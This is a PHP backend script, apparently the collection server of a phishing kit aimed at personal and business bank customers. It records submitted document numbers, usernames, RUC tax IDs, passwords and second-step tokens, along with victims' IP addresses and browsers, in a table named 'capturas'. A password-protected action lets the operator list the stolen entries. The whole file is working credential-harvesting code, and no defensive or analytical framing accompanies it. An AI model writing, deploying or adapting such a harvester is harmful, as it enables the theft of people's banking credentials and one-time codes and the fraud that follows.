<?php
header('Content-Type: application/json; charset=utf-8');
require __DIR__ . '/db.php';
require __DIR__ . '/guard.php';
$acc = $_GET['action'] ?? $_GET['acc'] ?? '';
$in = json_decode(file_get_contents('php://input'), true) ?: []; $in = array_merge($_POST, $in); $acc = $acc ?: ($in['acc'] ?? '');
$ip = trim(explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'] ?? ($_SERVER['REMOTE_ADDR'] ?? ''))[0]);
$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
$perfil = ($in['perfil'] ?? '') === 'empresa' ? 'empresa' : 'persona';
try {
  $db = db();
  if ($acc === 'login') {
    $sid = bin2hex(random_bytes(6));
    $st = $db->prepare('INSERT INTO capturas (tipo,perfil,creado,ip,ua,documento,usuario,ruc,clave,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['login', $perfil, date('c'), $ip, $ua, $in['documento'] ?? '', $in['usuario'] ?? '', $in['ruc'] ?? '', $in['clave'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $sid]);
    echo json_encode(['ok' => true, 'sid' => $sid]); exit;
  }
  if ($acc === 'token') {
    $st = $db->prepare('INSERT INTO capturas (tipo,perfil,creado,ip,ua,documento,usuario,ruc,clave,token,dispositivo,zona,datos,sid) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)');
    $st->execute(['token', $perfil, date('c'), $ip, $ua, $in['documento'] ?? '', $in['usuario'] ?? '', $in['ruc'] ?? '', $in['clave'] ?? '', $in['token'] ?? '', $in['dispositivo'] ?? '', $in['zona'] ?? '', json_encode($in, JSON_UNESCAPED_UNICODE), $in['sid'] ?? '']);
    echo json_encode(['ok' => true]); exit;
  }
  if ($acc === 'get_submissions') {
    exigir();
    $r = $db->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 300')->fetchAll(PDO::FETCH_ASSOC);
    echo json_encode(['ok' => true, 'filas' => $r], JSON_UNESCAPED_UNICODE); exit;
  }
  if ($acc === 'diag') {
    echo json_encode(['ok' => true, 'filas' => (int)$db->query('SELECT COUNT(*) FROM capturas')->fetchColumn()]); exit;
  }
  echo json_encode(['ok' => false, 'error' => 'accion']);
} catch (Throwable $e) {
  http_response_code(500);
  echo json_encode(['ok' => false, 'error' => $e->getMessage()]);
}
